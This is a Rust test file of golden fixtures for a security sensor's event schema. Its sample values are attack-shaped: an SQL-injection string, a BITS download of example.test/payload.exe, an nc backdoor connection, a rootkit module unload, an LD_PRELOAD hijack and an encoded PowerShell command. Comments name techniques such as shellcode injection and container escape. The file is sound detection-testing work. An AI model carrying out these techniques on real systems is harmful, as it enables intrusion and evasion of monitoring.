            target_pid: 400,
            target_image_path: Some("/usr/local/bin/synthaea-agent".into()),
            target_unit: None,
            sender_is_watchdog: true,
            sender_unreliable: false,
            signals_lost: 0,
        }),
        "signal_sender_watchdog",
    );
}

#[test]
fn signal_events_lost_golden() {
    // v66 (#1103): the sensor's report of signals it had no room for, no signal and no target.
    assert_golden(
        &Event::Signal(SignalEvent {
            meta: EventMeta {
                pid: 900,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "signal_generate".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            signal: 0,
            target_pid: 0,
            target_image_path: None,
            target_unit: None,
            sender_is_watchdog: false,
            sender_unreliable: false,
            signals_lost: 19_182,
        }),
        "signal_events_lost",
    );
}

#[test]
fn xpc_connect_golden() {
    // v21 (#96): a process connecting to tccd's XPC service by name.
    assert_golden(
        &Event::XpcConnect(XpcConnectEvent {
            meta: EventMeta {
                pid: 7001,
                ppid: 1,
                user: User::Unix { uid: 501, gid: 20 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "payload".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            service_name: "com.apple.tccd".into(),
            domain_type: 1,
        }),
        "xpc_connect",
    );
}

#[test]
fn socket_accept_golden() {
    // v19 (#263 Phase 2): peer address of a newly accepted connection — an
    // attacker's IP connecting to a listening backdoor.
    assert_golden(
        &Event::SocketAccept(SocketAcceptEvent {
            meta: EventMeta {
                pid: 8004,
                ppid: 8000,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_018_000_000_000,
                comm: "nc".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            listen_fd: 3,
            accepted_fd: 4,
            peer_addr: "203.0.113.42".parse().unwrap(),
            peer_port: 54321,
        }),
        "socket_accept",
    );
}

#[test]
fn socket_create_golden() {
    // v42 (#263): AF_PACKET/SOCK_RAW — the shape bind/connect/accept never see,
    // since raw sockets don't go through those calls the same way.
    assert_golden(
        &Event::SocketCreate(SocketCreateEvent {
            meta: EventMeta {
                pid: 8101,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_019_000_000_000,
                comm: "tcpdump".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            domain: 17,
            socket_type: 3,
            protocol: 768,
            fd: 5,
        }),
        "socket_create",
    );
}

#[test]
fn package_change_upgraded_golden() {
    // v43 (#87): a diffed inventory snapshot, not a kernel event — pid/ppid 0 and
    // comm names the package manager, same convention as `HttpRequestEvent`.
    assert_golden(
        &Event::PackageChange(PackageChangeEvent {
            meta: EventMeta {
                pid: 0,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_020_000_000_000,
                comm: "dpkg".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            package: "openssl".into(),
            change: PackageChangeKind::Upgraded,
            previous_version: Some("3.0.13-1".into()),
            version: Some("3.0.15-1".into()),
        }),
        "package_change_upgraded",
    );
}

#[test]
fn policy_denial_golden() {
    // v23 (#297): a SELinux AVC denial — httpd blocked (enforcing mode) from
    // reading a file labeled for a user's home directory, the classic
    // web-shell-reading-secrets shape. `action` is absent: this fixture
    // predates #813, which taught the AVC parser to recover the requested
    // permission set — see the type's doc. Frozen as-is; a v23 fixture must
    // keep producing what v23 actually produced.
    // v30 (#427): `object_path` from the AVC record's `path=`/`name=`.
    assert_golden(
        &Event::PolicyDenial(PolicyDenialEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix { uid: 48, gid: 48 },
                timestamp_ns: 1_756_900_100_000_000_000,
                comm: "httpd".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            mechanism: POLICY_MECHANISM_SELINUX.into(),
            subject_context: Some("system_u:system_r:httpd_t:s0".into()),
            object_context: Some("system_u:object_r:user_home_t:s0".into()),
            object_class: Some("file".into()),
            action: None,
            enforced: true,
            object_path: Some("/home/alice/.ssh/id_rsa".into()),
        }),
        "policy_denial",
    );
}

#[test]
fn policy_denial_with_action_golden() {
    // The #813 shape: the AVC parser recovered the requested permission set, which is
    // carried as written (space-joined, `{ read write }` -> "read write"). The
    // `policy_denial` fixture above stays action-less, as v23 produced it; this one pins
    // the field the SELinux denial-drift rule's dedup key now depends on.
    assert_golden(
        &Event::PolicyDenial(PolicyDenialEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix { uid: 48, gid: 48 },
                timestamp_ns: 1_756_900_100_000_000_000,
                comm: "httpd".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            mechanism: POLICY_MECHANISM_SELINUX.into(),
            subject_context: Some("system_u:system_r:httpd_t:s0".into()),
            object_context: Some("system_u:object_r:user_home_t:s0".into()),
            object_class: Some("file".into()),
            action: Some("read write".into()),
            enforced: true,
            object_path: Some("/home/alice/.ssh/id_rsa".into()),
        }),
        "policy_denial_with_action",
    );
}

#[test]
fn kernel_module_golden() {
    // v24 (#264): `delete_module(2)` unloading a module by name — the classic
    // rootkit-installation/removal primitive. `fd`/`image_len` are omitted
    // (skip_serializing_if), not null: only `finit_module`/`init_module`
    // populate those.
    assert_golden(
        &Event::KernelModule(KernelModuleEvent {
            meta: EventMeta {
                pid: 9005,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_023_000_000_000,
                comm: "rmmod".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            action: KernelModuleAction::Unload,
            name: Some("evil_rootkit".into()),
            fd: None,
            path: None,
            image_len: None,
        }),
        "kernel_module",
    );
}

#[test]
fn kernel_module_load_fd_golden() {
    // v29 (#457): `finit_module(2)` as modprobe issues it, with the fd
    // resolved to the module file in userspace. `name` stays absent: it lives
    // inside the image.
    assert_golden(
        &Event::KernelModule(KernelModuleEvent {
            meta: EventMeta {
                pid: 9011,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_029_000_000_000,
                comm: "modprobe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            action: KernelModuleAction::LoadFd,
            name: None,
            fd: Some(3),
            path: Some("/usr/lib/modules/6.12.0/kernel/drivers/net/dummy.ko.xz".into()),
            image_len: None,
        }),
        "kernel_module_load_fd",
    );
}

#[test]
fn bpf_operation_golden() {
    // v24 (#264): a filtered `bpf(2)` command — BPF_PROG_LOAD (5) here, the
    // eBPF-based defense-evasion primitive. BPF_MAP_LOOKUP_ELEM/UPDATE_ELEM and
    // every other command never reach this event stream (filtered in-kernel).
    assert_golden(
        &Event::BpfOperation(BpfEvent {
            meta: EventMeta {
                pid: 9006,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_024_000_000_000,
                comm: "evil_loader".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            cmd: 5, // BPF_PROG_LOAD
        }),
        "bpf_operation",
    );
}

#[test]
fn ptrace_golden() {
    // v25 (#265): PTRACE_ATTACH against a foreign process — the classic
    // debugger-based injection/credential-dumping pattern.
    assert_golden(
        &Event::Ptrace(PtraceEvent {
            meta: EventMeta {
                pid: 9001,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_019_000_000_000,
                comm: "gdb".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            request: 16, // PTRACE_ATTACH
            target_pid: 4242,
            addr: 0,
            data: 0,
        }),
        "ptrace",
    );
}

#[test]
fn identity_change_golden() {
    // v26 (#266): setresuid(2) dropping from root to an unprivileged uid —
    // the "effective"/"saved" fields only apply to the SetRes* kinds.
    assert_golden(
        &Event::IdentityChange(IdentityChangeEvent {
            meta: EventMeta {
                pid: 9007,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_025_000_000_000,
                comm: "su".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            kind: IdentityChangeKind::SetResUid,
            real: 1000,
            effective: Some(1000),
            saved: Some(0),
        }),
        "identity_change",
    );
}

#[test]
fn process_vm_read_golden() {
    // v25 (#265): reading another process's memory directly — the
    // credential-dumping/memory-scraping primitive on Linux.
    assert_golden(
        &Event::ProcessVmRead(ProcessVmReadEvent {
            meta: EventMeta {
                pid: 9002,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_020_000_000_000,
                comm: "scraper".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            target_pid: 4242,
            local_iov_count: 1,
            remote_iov_count: 1,
            remote_iov_len: 4096,
        }),
        "process_vm_read",
    );
}

#[test]
fn cap_set_golden() {
    // v26 (#266): a process granting itself CAP_SYS_ADMIN (bit 21) — the
    // capability-abuse primitive. v29 (#457): plus CAP_BPF (bit 39), in the
    // high word the sets now carry.
    assert_golden(
        &Event::CapSet(CapSetEvent {
            meta: EventMeta {
                pid: 9008,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_026_000_000_000,
                comm: "evil".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            target_pid: 0,
            effective: 1 << 21 | 1 << 39,
            permitted: 1 << 21 | 1 << 39,
            inheritable: 0,
        }),
        "cap_set",
    );
}

#[test]
fn process_vm_write_golden() {
    // v25 (#265): writing into another process's memory — shellcode injection
    // without ptrace's word-at-a-time POKEDATA interface.
    assert_golden(
        &Event::ProcessVmWrite(ProcessVmWriteEvent {
            meta: EventMeta {
                pid: 9003,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_021_000_000_000,
                comm: "injector".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            target_pid: 4242,
            local_iov_count: 1,
            remote_iov_count: 1,
            remote_iov_len: 256,
        }),
        "process_vm_write",
    );
}

#[test]
fn memfd_create_golden() {
    // v25 (#265): anonymous in-memory file — the fileless-execution primitive
    // (memfd_create + write + execveat(fd, "", AT_EMPTY_PATH)).
    assert_golden(
        &Event::MemfdCreate(MemfdCreateEvent {
            meta: EventMeta {
                pid: 9004,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_022_000_000_000,
                comm: "dropper".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            name: "payload".into(),
            flags: 1, // MFD_CLOEXEC
            fd: 3,    // v32 (#510): the first free descriptor after stdio
        }),
        "memfd_create",
    );
}

#[test]
fn namespace_golden() {
    // v26 (#266): setns(2) joining a host network namespace from inside a
    // container — the container-escape primitive.
    assert_golden(
        &Event::Namespace(NamespaceEvent {
            meta: EventMeta {
                pid: 9009,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_027_000_000_000,
                comm: "nsenter".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            syscall: NamespaceSyscall::SetNs,
            fd: Some(3),
            flags: 0x4000_0000, // CLONE_NEWNET
        }),
        "namespace",
    );
}

#[test]
fn unit_stop_golden() {
    // v62 (#1085): the stop of a security-tool unit, an event of its own and not an open flag.
    assert_golden(
        &Event::UnitStop(UnitStopEvent {
            meta: EventMeta {
                pid: 1,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "auditd.service".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            unit: "auditd.service".into(),
        }),
        "unit_stop",
    );
}

#[test]
fn bits_job_golden() {
    // v48 (#284): `bitsadmin /transfer` adding a file to a BITS job. The
    // service does the download; this record names the client that asked.
    assert_golden(
        &Event::BitsJob(BitsJobEvent {
            meta: EventMeta {
                pid: 6412,
                ppid: 5120,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_029_000_000_000,
                comm: "bitsadmin.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            job_id: "{c40080ab-6fe4-418a-8ba6-c271c5298f18}".into(),
            job_title: "update".into(),
            state: BitsJobState::FileAdded,
            url: "https://example.test/payload.exe".into(),
            local_path: r"C:\Users\u\AppData\Local\Temp\p.exe".into(),
            bytes_transferred: None,
            hresult: None,
        }),
        "bits_job",
    );
}

#[test]
fn bits_job_transfer_error_golden() {
    // v48 (#284): the same job failing mid-transfer, reported by the BITS
    // service and attributed to the client that added the file.
    assert_golden(
        &Event::BitsJob(BitsJobEvent {
            meta: EventMeta {
                pid: 6412,
                ppid: 5120,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_030_000_000_000,
                comm: "bitsadmin.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            job_id: "{c40080ab-6fe4-418a-8ba6-c271c5298f18}".into(),
            job_title: "update".into(),
            state: BitsJobState::TransferError,
            url: "https://example.test/payload.exe".into(),
            local_path: r"C:\Users\u\AppData\Local\Temp\p.exe".into(),
            bytes_transferred: Some(1917),
            hresult: Some(0x8019_0194), // BG_E_HTTP_ERROR_404
        }),
        "bits_job_transfer_error",
    );
}

#[test]
fn prctl_securebits_golden() {
    // v34 (#457): PR_SET_SECUREBITS locking SECBIT_NOROOT (bit 0) and its
    // LOCKED twin (bit 1) — the process tree can never regain root's implicit
    // capabilities. PR_CAPBSET_DROP is the second option that reaches this
    // stream; every other prctl option is filtered in-kernel.
    assert_golden(
        &Event::Prctl(PrctlEvent {
            meta: EventMeta {
                pid: 9010,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_028_000_000_000,
                comm: "sandbox_init".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            option: schema::PR_SET_SECUREBITS,
            arg: 0b11, // SECBIT_NOROOT | SECBIT_NOROOT_LOCKED
        }),
        "prctl",
    );
}

#[test]
fn rlimit_golden() {
    // v74 (#529): a CPU limit of 1 second set on auditd with a direct `prlimit64` call, the
    // path the exec of the `prlimit` command does not show.
    assert_golden(
        &Event::Rlimit(RlimitEvent {
            meta: EventMeta {
                pid: 7002,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "python3".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            target_pid: 612,
            resource: schema::RLIMIT_CPU,
            soft: 1,
            hard: 1,
            target_image_path: Some("/usr/sbin/auditd".into()),
            target_unit: Some("auditd".into()),
        }),
        "rlimit",
    );
}

#[test]
fn http_request_golden() {
    // v36 (#478): a SQL-injection probe seen in a web access log. The value of the
    // matched parameter is the only value that leaves the host; the other parameter
    // is reduced to its name. No process behind the line: pid/ppid 0.
    assert_golden(
        &Event::HttpRequest(HttpRequestEvent {
            meta: EventMeta {
                pid: 0,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_029_000_000_000,
                comm: "http-access-log".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            client: Some("203.0.113.9".parse().unwrap()),
            method: Some("GET".into()),
            path: "/index.php".into(),
            param_names: vec!["id".into(), "page".into()],
            status: 200,
            signature: HttpSignature::SqlInjection,
            evidence: Some(HttpEvidence {
                param: "id".into(),
                value: "1' OR '1'='1".into(),
            }),
            scanner: None,
            truncated: false,
        }),
        "http_request",
    );
}

#[test]
fn http_request_scanner_golden() {
    // v36 (#478): a scanner named by its User-Agent. Only the tool name is kept,
    // and a request line the server could not parse leaves `method` out.
    assert_golden(
        &Event::HttpRequest(HttpRequestEvent {
            meta: EventMeta {
                pid: 0,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_030_000_000_000,
                comm: "http-access-log".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            client: None,
            method: None,
            path: "/".into(),
            param_names: Vec::new(),
            status: 400,
            signature: HttpSignature::ScannerUserAgent,
            evidence: None,
            scanner: Some("nikto".into()),
            truncated: true,
        }),
        "http_request_scanner",
    );
}

#[test]
fn http_summary_golden() {
    // v36 (#478): one 60 s window of one access log.
    assert_golden(
        &Event::HttpSummary(HttpSummaryEvent {
            meta: EventMeta {
                pid: 0,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_756_900_031_000_000_000,
                comm: "http-access-log".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            source: "/var/log/nginx/access.log".into(),
            window_secs: 60,
            requests: 412,
            status_4xx: 37,
            status_5xx: 2,
            distinct_clients: 19,
            top_clients: vec![
                HttpClientCount {
                    client: "198.51.100.7".parse().unwrap(),
                    failures: 31,
                },
                HttpClientCount {
                    client: "2001:db8::5".parse().unwrap(),
                    failures: 4,
                },
            ],
        }),
        "http_summary",
    );
}

#[test]
fn unbounded_cmdline_survives() {
    // Audit F-4: multi-kilobyte encoded command lines must round-trip untouched.
    let long = format!("powershell.exe -EncodedCommand {}", "A".repeat(8 * 1024));
    let event = Event::Exec(ExecEvent {
        meta: EventMeta {
            pid: 1,
            ppid: 0,
            user: User::Unknown,
            timestamp_ns: 0,
            comm: "powershell.exe".into(),
            container: None,
            process_generation: None,
            parent_process_generation: None,
        },
        image_path: r"C:\long\path\that\exceeds\the\old\256\byte\limit".repeat(8),
        cmdline: long.clone(),
        argv: vec![],
        parent_comm: None,
        spoofed_parent_pid: None,
        parent_image_path: None,
        parent_cmdline: None,
        sha256: None,
        signature: None,
        original_file_name: None,
        company_name: None,
        file_description: None,
        product_name: None,
        image_file_id: None,
        image_realpath: None,
        cmdline_truncated: false,
        argv_omitted_bytes: None,
        env_security: Vec::new(),
    });
    let back: Event = serde_json::from_str(&serde_json::to_string(&event).unwrap()).unwrap();
    match &back {
        Event::Exec(e) => assert_eq!(e.cmdline, long),
        other => panic!("wrong variant: {other:?}"),
    }
}

#[test]
fn ml_cmdline_is_the_canonical_nul_joined_form() {
    // Parity contract with `synthaea_ml.data.canonical.cmdline_str`: the ML cmdline
    // scorer's input is argv joined+terminated by NUL, NOT the sensor's display
    // `cmdline` string (which the Linux userspace sensor space-joins — feeding that
    // to the extractor collapses token_count to 1).
    let mk = |cmdline: &str, argv: &[&str]| ExecEvent {
        meta: EventMeta {
            pid: 1,
            ppid: 0,
            user: User::Unknown,
            timestamp_ns: 0,
            comm: "x".into(),
            container: None,
            process_generation: None,
            parent_process_generation: None,
        },
        image_path: String::new(),
        cmdline: cmdline.into(),
        argv: argv.iter().map(|s| (*s).to_string()).collect(),
        parent_comm: None,
        spoofed_parent_pid: None,
        parent_image_path: None,
        parent_cmdline: None,
        sha256: None,
        signature: None,
        original_file_name: None,
        company_name: None,
        file_description: None,
        product_name: None,
        image_file_id: None,
        image_realpath: None,
        cmdline_truncated: false,
        argv_omitted_bytes: None,
        env_security: Vec::new(),
    };

    // Linux execve: argv present → NUL-joined, ignoring the space-joined `cmdline`.
    assert_eq!(
        mk(
            "curl -fsSL https://x.test",
            &["curl", "-fsSL", "https://x.test"]
        )
        .ml_cmdline(),
        "curl\0-fsSL\0https://x.test\0",
    );
    // Single token still gets its terminator.
    assert_eq!(
        mk("/tmp/payload", &["/tmp/payload"]).ml_cmdline(),
        "/tmp/payload\0"
    );
    // Windows/ETW: no argv → the flat cmdline verbatim, as one token.
    assert_eq!(
        mk("powershell.exe -EncodedCommand ZWNobw==", &[]).ml_cmdline(),
        "powershell.exe -EncodedCommand ZWNobw==",
    );
    // A token containing spaces (e.g. `sh -c "a b"`) is preserved whole.
    assert_eq!(
        mk("", &["sh", "-c", "chmod +x x"]).ml_cmdline(),
        "sh\0-c\0chmod +x x\0",
    );
    // `env_security` (#363) never reaches the ML input: the captured linker
    // environment is rule evidence, not a model feature, and must not leak into
    // what the scorer tokenizes (or into training data exported from it).
    let mut preloaded = mk("ls", &["ls"]);
    preloaded.env_security = vec![("LD_PRELOAD".into(), "/tmp/x.so".into())];
    assert_eq!(preloaded.ml_cmdline(), "ls\0");
}

#[test]
fn meta_accessor_covers_all_variants() {
    let meta = EventMeta {
        pid: 7,
        ppid: 1,
        user: User::Unix { uid: 1, gid: 1 },
        timestamp_ns: 42,
        comm: "x".into(),
        container: None,
        process_generation: None,
        parent_process_generation: None,
    };
    let events = [
        Event::Exec(ExecEvent {
            meta: meta.clone(),
            image_path: String::new(),
            cmdline: String::new(),
            argv: vec![],
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        Event::FileOpen(FileOpenEvent {
            meta: meta.clone(),
            path: String::new(),
            flags: 0,
        }),
        Event::Connect(ConnectEvent {
            meta: meta.clone(),
            daddr: "10.0.0.1".parse::<IpAddr>().unwrap(),
            dport: 80,
        }),
        Event::DnsQuery(DnsQueryEvent {
            meta: meta.clone(),
            query: String::new(),
            qtype: 1,
            result: None,
            results: Vec::new(),
            results_truncated: false,
            status: 0,
        }),
        Event::RegistrySet(RegistrySetEvent {
            meta: meta.clone(),
            key: RegistryKey::Unresolved {
                relative_name: String::new(),
            },
            value_name: String::new(),
            data_type: 1,
            data: None,
        }),
        Event::ImageLoad(ImageLoadEvent {
            meta: meta.clone(),
            image_path: String::new(),
        }),
        Event::ScriptBlock(ScriptBlockEvent {
            meta: meta.clone(),
            script_block_id: String::new(),
            path: None,
            text: String::new(),
            message_number: 1,
            message_total: 1,
        }),
        Event::WmiActivity(WmiActivityEvent {
            meta: meta.clone(),
            namespace: String::new(),
            query: None,
            method: None,
        }),
        Event::LogCleared(LogClearedEvent {
            meta: meta.clone(),
            channel: String::new(),
            subject_user: String::new(),
            subject_logon_id: None,
            backup_path: None,
        }),
        Event::KerberosDelegationFailure(KerberosDelegationFailureEvent {
            meta: meta.clone(),
            kind: KerberosDelegationFailureKind::UnconstrainedDelegationDenied,
            target_server: String::new(),
            target_user: String::new(),
            target_domain: String::new(),
            caller_user: String::new(),
            caller_domain: String::new(),
        }),
        Event::NtlmAuth(NtlmAuthEvent {
            meta: meta.clone(),
            direction: NtlmDirection::Incoming,
            user: String::new(),
            target: String::new(),
            remote_address: None,
            ntlm_version: String::new(),
            status: None,
        }),
        Event::LdapSearch(LdapSearchEvent {
            meta: meta.clone(),
            filter: String::new(),
            base_dn: String::new(),
            scope: 0,
            attributes: Vec::new(),
        }),
        Event::Defender(DefenderEvent {
            meta: meta.clone(),
            kind: DefenderEventKind::ProtectionDisabled,
            detection_id: None,
            threat_name: None,
            severity_id: None,
            category_id: None,
            action_id: None,
            path: None,
            process_name: None,
            user: None,
            setting: None,
            old_value: None,
            new_value: None,
        }),
        Event::AmsiContent(AmsiContentEvent {
            meta: meta.clone(),
            session: 0,
            app_name: String::new(),
            content_name: None,
            content_size: 0,
            original_size: 0,
            text: None,
            text_truncated: false,
            content_hash: String::new(),
            scan_result: 0,
        }),
        Event::AssemblyLoad(AssemblyLoadEvent {
            meta: meta.clone(),
            assembly_name: String::new(),
            flags: 2,
        }),
        Event::SmbConnect(SmbConnectEvent {
            meta: meta.clone(),
            server_name: String::new(),
        }),
        Event::UdpSend(UdpSendEvent {
            meta: meta.clone(),
            daddr: "10.0.0.1".parse::<IpAddr>().unwrap(),
            dport: 53,
            size: 0,
        }),
        Event::UdpRecv(UdpRecvEvent {
            meta: meta.clone(),
            peer_addr: "10.0.0.1".parse::<IpAddr>().unwrap(),
            peer_port: 53,
            size: 0,
        }),
        Event::Auth(AuthEvent {
            meta: meta.clone(),
            outcome: AuthOutcome::Success,
            kind: AuthKind::Logon,
            target_user: String::new(),
            target_user_sid: None,
            source_address: None,
            status_code: None,
        }),
        Event::Session(SessionEvent {
            meta: meta.clone(),
            state: SessionState::Logon,
            session_id: None,
            target_user: String::new(),
            source_address: None,
            console: false,
        }),
        Event::ListenPort(ListenPortEvent {
            meta: meta.clone(),
            local_addr: "0.0.0.0".parse::<IpAddr>().unwrap(),
            local_port: 0,
            protocol: 6,
        }),
        Event::NetworkFlow(NetworkFlowEvent {
            meta: meta.clone(),
            local_port: 0,
            daddr: "10.0.0.1".parse::<IpAddr>().unwrap(),
            dport: 0,
            protocol: 6,
            bytes_sent: None,
            bytes_received: None,
            packets_sent: None,
            packets_received: None,
        }),
        Event::TlsCapture(TlsCaptureEvent {
            meta: meta.clone(),
            direction: TlsDirection::Read,
            lib_type: TlsLibraryType::GnuTls,
            data: vec![],
        }),
        Event::ReadlineInput(ReadlineInputEvent {
            meta: meta.clone(),
            shell_type: ShellType::Zsh,
            input: String::new(),
        }),
        Event::FileWrite(FileWriteEvent {
            meta: meta.clone(),
            fd: 3,
            bytes_requested: 0,
        }),
        Event::FileDelete(FileDeleteEvent {
            meta: meta.clone(),
            path: String::new(),
        }),
        Event::FileRename(FileRenameEvent {
            meta: meta.clone(),
            old_path: String::new(),
            new_path: String::new(),
            exchange: false,
            executable_path: None,
        }),
        Event::FileSetTime(FileSetTimeEvent {
            meta: meta.clone(),
            path: String::new(),
            creation_time: None,
            last_access_time: None,
            last_write_time: None,
            change_time: None,
        }),
        Event::SocketBind(SocketBindEvent {
            meta: meta.clone(),
            local_addr: "0.0.0.0".parse::<IpAddr>().unwrap(),
            local_port: 0,
        }),
        Event::FileChmod(FileChmodEvent {
            meta: meta.clone(),
            path: String::new(),
            mode: 0,
        }),
        Event::FileChown(FileChownEvent {
            meta: meta.clone(),
            path: String::new(),
            uid: 0,
            gid: 0,
        }),
        Event::SocketListen(SocketListenEvent {
            meta: meta.clone(),
            local_addr: None,
            local_port: None,
            backlog: 0,
        }),
        Event::TccDecision(TccDecisionEvent {
            meta: meta.clone(),
            service: String::new(),
            allowed: false,
            auth_value: 0,
            auth_reason: None,
            client: None,
        }),
        Event::GatekeeperVerdict(GatekeeperVerdictEvent {
            meta: meta.clone(),
            target: String::new(),
            team_id: None,
            signing_id: None,
            result_code: 0,
        }),
        Event::FileQuarantine(FileQuarantineEvent {
            meta: meta.clone(),
            path: String::new(),
            agent: None,
            origin_url: None,
            referrer_url: None,
        }),
        Event::Mount(MountEvent {
            meta: meta.clone(),
            mount_point: String::new(),
            source: None,
            fs_type: None,
            readonly: false,
            mounted: true,
        }),
        Event::Signal(SignalEvent {
            meta: meta.clone(),
            signal: 0,
            target_pid: 0,
            target_image_path: None,
            target_unit: None,
            sender_is_watchdog: false,
            sender_unreliable: false,
            signals_lost: 0,
        }),
        Event::XpcConnect(XpcConnectEvent {
            meta: meta.clone(),
            service_name: String::new(),
            domain_type: 0,
        }),
        Event::SocketAccept(SocketAcceptEvent {
            meta: meta.clone(),
            listen_fd: 0,
            accepted_fd: 0,
            peer_addr: "0.0.0.0".parse::<IpAddr>().unwrap(),
            peer_port: 0,
        }),
        Event::FileSetxattr(FileSetxattrEvent {
            meta: meta.clone(),
            path: String::new(),
            name: String::new(),
        }),
        Event::FileRemovexattr(FileRemovexattrEvent {
            meta: meta.clone(),
            path: String::new(),
            name: String::new(),
        }),
        Event::PolicyDenial(PolicyDenialEvent {
            meta: meta.clone(),
            mechanism: POLICY_MECHANISM_SELINUX.into(),
            subject_context: None,
            object_context: None,
            object_class: None,
            action: None,
            enforced: false,
            object_path: None,
        }),
        Event::KernelModule(KernelModuleEvent {
            meta: meta.clone(),
            action: KernelModuleAction::Load,
            name: None,
            fd: None,
            path: None,
            image_len: None,
        }),
        Event::BpfOperation(BpfEvent {
            meta: meta.clone(),
            cmd: 0,
        }),
        Event::IdentityChange(IdentityChangeEvent {
            meta: meta.clone(),
            kind: IdentityChangeKind::SetUid,
            real: 0,
            effective: None,
            saved: None,
        }),
        Event::CapSet(CapSetEvent {
            meta: meta.clone(),
            target_pid: 0,
            effective: 0,
            permitted: 0,
            inheritable: 0,
        }),
        Event::Namespace(NamespaceEvent {
            meta: meta.clone(),
            syscall: NamespaceSyscall::Unshare,
            fd: None,
            flags: 0,
        }),
        Event::SocketCreate(SocketCreateEvent {
            meta: meta.clone(),
            domain: 2,
            socket_type: 1,
            protocol: 6,
            fd: 0,
        }),
        Event::PackageChange(PackageChangeEvent {
            meta: meta.clone(),
            package: "x".into(),
            change: PackageChangeKind::Added,
            previous_version: None,
            version: Some("1".into()),
        }),
        Event::UnitStop(UnitStopEvent {
            meta: meta.clone(),
            unit: "auditd.service".into(),
        }),
        Event::RemoteThread(RemoteThreadEvent {
            meta: meta.clone(),
            creator_image_path: None,
            target_pid: 8,
            target_image_path: None,
            thread_id: 9,
            start_address: 0x10,
        }),
        Event::ProcessAccess(ProcessAccessEvent {
            meta: meta.clone(),
            caller_image_path: None,
            target_pid: 8,
            target_image_path: None,
            desired_access: 0x10,
            status: 0,
        }),
    ];
    for e in &events {
        assert_eq!(e.meta().pid, 7);
    }
}
